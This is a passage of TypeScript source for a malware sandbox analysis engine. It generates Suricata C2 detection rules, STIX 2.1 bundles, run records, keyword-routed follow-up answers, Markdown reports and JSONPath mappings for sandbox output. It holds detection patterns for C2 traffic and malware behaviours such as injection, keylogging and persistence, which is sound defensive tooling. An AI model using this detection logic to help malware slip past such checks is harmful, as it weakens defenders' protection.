            : `alert http any any -> any any (msg:"Malspark ${family} C2 HTTP"; http.host; content:"${host.indicator.replace(/^https?:\/\//i, '').split('/')[0]}"; nocase; sid:9100002; rev:1;)`,
        autoGenerated: true,
        matchesSample: true,
        matchDetail: `Targets extracted ${host.kind} indicator ${host.indicator}.`,
        sourceEvidence: [host.evidenceId],
        compileError: null,
      });
    }

    // Build STIX 2.1 bundle
    const stixObjects: Array<Record<string, unknown>> = [];
    const malwareId = `malware--${crypto.createHash('md5').update(`${sample.sha256}:malware`).digest('hex').replace(/^(.{8})(.{4})(.{4})(.{4})(.{12})$/, '$1-$2-$3-$4-$5')}`;
    const fileId = `file--${crypto.createHash('md5').update(`${sample.sha256}:file`).digest('hex').replace(/^(.{8})(.{4})(.{4})(.{4})(.{12})$/, '$1-$2-$3-$4-$5')}`;
    const makeUuidFrom = (seed: string) =>
      crypto.createHash('md5').update(seed).digest('hex').replace(/^(.{8})(.{4})(.{4})(.{4})(.{12})$/, '$1-$2-$3-$4-$5');

    stixObjects.push({
      type: 'malware',
      spec_version: '2.1',
      id: malwareId,
      name: family,
      description: familyDescription,
      is_family: verdict !== 'SAFE',
      x_malspark_evidence_refs: [staticEvId],
    });
    stixObjects.push({
      type: 'file',
      spec_version: '2.1',
      id: fileId,
      name: sample.filename,
      size: sample.sizeBytes,
      mime_type: sample.mimeType,
      hashes: { 'SHA-256': sample.sha256, MD5: sample.md5, 'SHA-1': sample.sha1 },
      x_malspark_evidence_refs: [staticEvId],
    });
    stixObjects.push({
      type: 'relationship',
      spec_version: '2.1',
      id: `relationship--${makeUuidFrom(`${malwareId}:sample:${fileId}`)}`,
      relationship_type: 'sample-of',
      source_ref: fileId,
      target_ref: malwareId,
      x_malspark_confidence: Number((confidence / 100).toFixed(2)),
      x_malspark_evidence_refs: [staticEvId],
    });

    for (const net of networkIndicators.slice(0, 6)) {
      const objType = net.kind === 'IP' ? 'ipv4-addr' : net.kind === 'URL' ? 'url' : 'domain-name';
      const objId = `${objType}--${makeUuidFrom(`${sample.sha256}:${objType}:${net.indicator}`)}`;
      stixObjects.push({
        type: objType,
        spec_version: '2.1',
        id: objId,
        value: net.indicator,
        x_malspark_evidence_refs: [net.evidenceId],
      });
      stixObjects.push({
        type: 'relationship',
        spec_version: '2.1',
        id: `relationship--${makeUuidFrom(`${malwareId}:net:${objId}`)}`,
        relationship_type: 'communicates-with',
        source_ref: malwareId,
        target_ref: objId,
        x_malspark_confidence: Number((net.confidence / 100).toFixed(2)),
        x_malspark_evidence_refs: [net.evidenceId],
      });
    }

    for (const ttp of mitreTechniques.slice(0, 6)) {
      const apId = `attack-pattern--${makeUuidFrom(`${sample.sha256}:ttp:${ttp.id}`)}`;
      stixObjects.push({
        type: 'attack-pattern',
        spec_version: '2.1',
        id: apId,
        name: ttp.name,
        external_references: [{ source_name: 'mitre-attack', external_id: ttp.id }],
        x_malspark_evidence_refs: [ttp.evidenceId],
      });
      stixObjects.push({
        type: 'relationship',
        spec_version: '2.1',
        id: `relationship--${makeUuidFrom(`${malwareId}:uses:${apId}`)}`,
        relationship_type: 'uses',
        source_ref: malwareId,
        target_ref: apId,
        x_malspark_confidence: Number((confidence / 100).toFixed(2)),
        x_malspark_evidence_refs: [ttp.evidenceId],
      });
    }

    const stixBundle: SandboxStixBundle = {
      type: 'bundle',
      id: `bundle--${makeUuidFrom(`${sample.sha256}:${completedIso}`)}`,
      objects: stixObjects,
    };

    const run: SandboxAnalysisRun = {
      id: `run_${crypto.randomBytes(5).toString('hex')}`,
      sampleId: sample.id,
      profile,
      staticProvider,
      sandboxProvider,
      status: 'COMPLETED',
      startedAt,
      completedAt: completedIso,
      durationMs,
      verdict,
      riskScore,
      confidence,
      severity,
      family,
      familyDescription,
      tactics,
      executiveSummary,
      keyFindings,
      recommendations,
      pipelineStages,
      hashes: {
        md5: sample.md5,
        sha1: sample.sha1,
        sha256: sample.sha256,
        sha512: sample.sha512,
      },
      entropy: {
        value: entropyVal,
        classification: entropyClass,
      },
      magicBytes: sample.magicBytes,
      architecture: sample.architecture,
      packerHint,
      staticImports,
      staticSections,
      staticExports,
      embeddedResources,
      apiCapabilities,
      decodedConfig,
      callMap,
      yaraMatches: yaraMatchesWithSample,
      hashLookups,
      extractedStrings: extracted,
      hexPreview: buildHexPreview(sample.buffer),
      processes,
      fileOperations,
      registryOperations,
      sandboxSignatures,
      networkIndicators,
      mitreTechniques,
      generatedRules,
      stixBundle,
      evidenceLedger,
      qaResults,
      agentRoster,
      discussionEvents,
      debate,
      attachedReportSummary,
    };

    sample.runs.unshift(run);
    if (sample.runs.length > 15) {
      sample.runs = sample.runs.slice(0, 15);
    }

    return run;
  }

  public askFollowUp(
    sampleId: string,
    question: string,
    runId?: string
  ): SandboxQuestionAnswer {
    const sample = this.samples.get(sampleId);
    if (!sample) throw new Error('Sample not found.');
    const run = runId ? sample.runs.find((r) => r.id === runId) : sample.runs[0];
    if (!run) throw new Error('No analysis run found for this sample.');

    const q = question.trim();
    const ql = q.toLowerCase();
    const staticId = run.evidenceLedger[0]?.id || 'ev_0001';

    if (/network|c2|url|domain|ip|connect|beacon|http|outbound|smtp/.test(ql)) {
      if (run.networkIndicators.length === 0) {
        return {
          question: q,
          assessment: 'NOT_OBSERVED',
          answer: 'No embedded URLs, domains, or external IPv4 indicators were observed in this run.',
          evidenceIds: [staticId],
        };
      }
      const flagged = run.networkIndicators.filter((n) => n.verdict === 'malicious' || n.verdict === 'suspicious');
      return {
        question: q,
        assessment: flagged.length > 0 ? 'CONFIRMED' : 'SUSPECTED',
        answer: `Observed ${run.networkIndicators.length} network IOC(s): ${run.networkIndicators.map((n) => `${n.indicator} (${n.verdict})`).join('; ')}.`,
        evidenceIds: run.networkIndicators.map((n) => n.evidenceId),
      };
    }

    if (/persist|registry|startup|run key|autorun/.test(ql)) {
      if (run.registryOperations.length > 0) {
        return {
          question: q,
          assessment: 'CONFIRMED',
          answer: `Persistence behavior detected: ${run.registryOperations.map((r) => `${r.action} ${r.key}`).join('; ')}.`,
          evidenceIds: run.registryOperations.map((r) => r.evidenceId),
        };
      }
      return {
        question: q,
        assessment: 'NOT_OBSERVED',
        answer: 'No registry persistence or startup Run key modifications were observed.',
        evidenceIds: [staticId],
      };
    }

    if (/inject|virtualalloc|writeprocess|keylog|api|yara|static|hash|family/.test(ql)) {
      const relevant = run.evidenceLedger.filter(
        (e) => e.category === 'STATIC' || e.category === 'YARA' || e.category === 'HASH' || e.category === 'SCRIPT'
      );
      return {
        question: q,
        assessment: run.verdict === 'SAFE' ? 'NOT_OBSERVED' : 'CONFIRMED',
        answer: `${run.family} (${run.familyDescription}) — ${relevant.map((e) => e.title).join('; ') || run.executiveSummary}`,
        evidenceIds: relevant.slice(0, 4).map((e) => e.id),
      };
    }

    const highSignals = run.evidenceLedger.filter((e) => e.severity !== 'INFO');
    return {
      question: q,
      assessment: highSignals.length > 0 ? 'CONFIRMED' : 'NOT_OBSERVED',
      answer: `${run.verdict} (${run.family}, ${run.confidence}% confidence): ${run.executiveSummary}`,
      evidenceIds: (highSignals.length > 0 ? highSignals : run.evidenceLedger).slice(0, 4).map((e) => e.id),
    };
  }

  public formatRunMarkdown(sample: SandboxSampleRecord, run: SandboxAnalysisRun): string {
    const lines: string[] = [
      `# Sandbox Analysis Report: ${sample.filename}`,
      '',
      `- **Sample ID**: \`${sample.id}\``,
      `- **Run ID**: \`${run.id}\``,
      `- **Profile**: \`${run.profile}\``,
      `- **Verdict**: **${run.verdict}** (Risk Score: ${run.riskScore}/100, Severity: ${run.severity}, Confidence: ${run.confidence}%)`,
      `- **SHA-256**: \`${sample.sha256}\``,
      `- **MD5**: \`${sample.md5}\``,
      `- **Format**: ${sample.magicType} (${sample.sizeBytes} bytes, Entropy ${run.entropy.value} bits/byte)`,
      '',
      '## Executive Summary',
      run.executiveSummary,
      '',
      '## YARA Matches',
      ...(run.yaraMatches.length
        ? run.yaraMatches.map((m) => `- **${m.rule}** (${m.severity}): ${m.description}`)
        : ['- None']),
      '',
      '## MITRE ATT&CK Techniques',
      ...(run.mitreTechniques.length
        ? run.mitreTechniques.map((t) => `- **${t.id} · ${t.name}** (${t.tactic}): ${t.reason} [${t.evidenceId}]`)
        : ['- None mapped']),
      '',
      '## Network Indicators',
      ...(run.networkIndicators.length
        ? run.networkIndicators.map((n) => `- \`${n.indicator}\` (${n.kind}) -> **${n.verdict}** — ${n.note} [${n.evidenceId}]`)
        : ['- None extracted']),
      '',
      '## Evidence Ledger',
      ...run.evidenceLedger.map(
        (ev) => `- **${ev.id}** [${ev.severity}] (${ev.tool}): ${ev.title} — ${ev.detail}`
      ),
      '',
    ];
    return lines.join('\n');
  }

  public exportRun(sampleId: string, runId?: string): {
    sample: SandboxSampleDetail;
    run: SandboxAnalysisRun;
    markdown: string;
  } | null {
    const sample = this.samples.get(sampleId);
    if (!sample) return null;
    const run = runId ? sample.runs.find((r) => r.id === runId) : sample.runs[0];
    if (!run) return null;
    return {
      sample: this.getSampleDetail(sampleId)!,
      run,
      markdown: this.formatRunMarkdown(sample, run),
    };
  }

  private evalJsonPathValues(root: unknown, expr: string): unknown[] {
    const trimmed = expr.trim();
    if (!trimmed) return [];
    const normalized = trimmed.replace(/^\$\.?/, '');
    if (!normalized) return root === undefined ? [] : [root];

    // Recursive descent `..key`
    if (trimmed.startsWith('$..')) {
      const targetKey = trimmed.slice(3).split(/[.[]/)[0];
      const hits: unknown[] = [];
      const walk = (node: unknown) => {
        if (Array.isArray(node)) {
          node.forEach(walk);
        } else if (node && typeof node === 'object') {
          for (const [k, v] of Object.entries(node as Record<string, unknown>)) {
            if (k === targetKey) {
              if (Array.isArray(v)) hits.push(...v);
              else hits.push(v);
            }
            walk(v);
          }
        }
      };
      walk(root);
      return hits;
    }

    const segments = normalized.split('.').filter(Boolean);
    let current: unknown[] = [root];
    for (const seg of segments) {
      const next: unknown[] = [];
      const arrayMatch = seg.match(/^([^\[]+)\[(\*|\d*)\]$/);
      const key = arrayMatch ? arrayMatch[1] : seg;
      const idxRaw = arrayMatch ? arrayMatch[2] : null;

      for (const item of current) {
        if (!item || typeof item !== 'object') continue;
        const val = (item as Record<string, unknown>)[key];
        if (val === undefined || val === null) continue;
        if (idxRaw === '*' || idxRaw === '') {
          if (Array.isArray(val)) next.push(...val);
        } else if (idxRaw !== null) {
          if (Array.isArray(val) && Number(idxRaw) < val.length) next.push(val[Number(idxRaw)]);
        } else {
          next.push(val);
        }
      }
      current = next;
    }

    const flattened: unknown[] = [];
    for (const item of current) {
      if (Array.isArray(item)) flattened.push(...item);
      else flattened.push(item);
    }
    return flattened;
  }

  public previewRestMapping(
    sampleJson: unknown,
    mapping: Record<string, unknown>
  ): RestMappingPreview {
    const CHANNELS = [
      'processes',
      'signatures',
      'dropped_files',
      'hosts',
      'domains',
      'dns',
      'http',
      'tcp',
      'udp',
      'registry',
      'calls',
      'places',
      'channels',
    ];
    const MAX_PER_CHANNEL = 200;
    const channels: Record<string, RestMappingChannelResult> = {};

    for (const ch of CHANNELS) {
      const expr = typeof mapping[ch] === 'string' ? (mapping[ch] as string).trim() : '';
      if (!expr) {
        channels[ch] = { matched: 0, kept: 0, dropped: 0, truncated: false };
        continue;
      }
      try {
        if (!expr.startsWith('$')) {
          channels[ch] = { matched: 0, kept: 0, dropped: 0, truncated: false, error: 'JSONPath must start with $' };
          continue;
        }
        const rawMatches = this.evalJsonPathValues(sampleJson, expr);
        const nonEmpty = rawMatches.filter((v) => v !== null && v !== undefined && v !== '');
        const truncated = nonEmpty.length > MAX_PER_CHANNEL;
        const kept = Math.min(nonEmpty.length, MAX_PER_CHANNEL);
        const dropped = rawMatches.length - kept;
        channels[ch] = {
          matched: rawMatches.length,
          kept,
          dropped,
          truncated,
        };
      } catch (err) {
        channels[ch] = {
          matched: 0,
          kept: 0,
          dropped: 0,
          truncated: false,
          error: err instanceof Error ? err.message : 'Invalid JSONPath',
        };
      }
    }

    const shaExpr = typeof mapping.target_sha256 === 'string' ? mapping.target_sha256.trim() : '';
    let targetSha: string | null = null;
    if (shaExpr) {
      const vals = this.evalJsonPathValues(sampleJson, shaExpr);
      const firstStr = vals.find((v) => typeof v === 'string' && v.trim().length > 0);
      if (typeof firstStr === 'string') targetSha = firstStr.trim();
    }

    return {
      target_sha256: targetSha,
      channels,
    };
  }
}

export const sandboxEngine = new SandboxEngine();
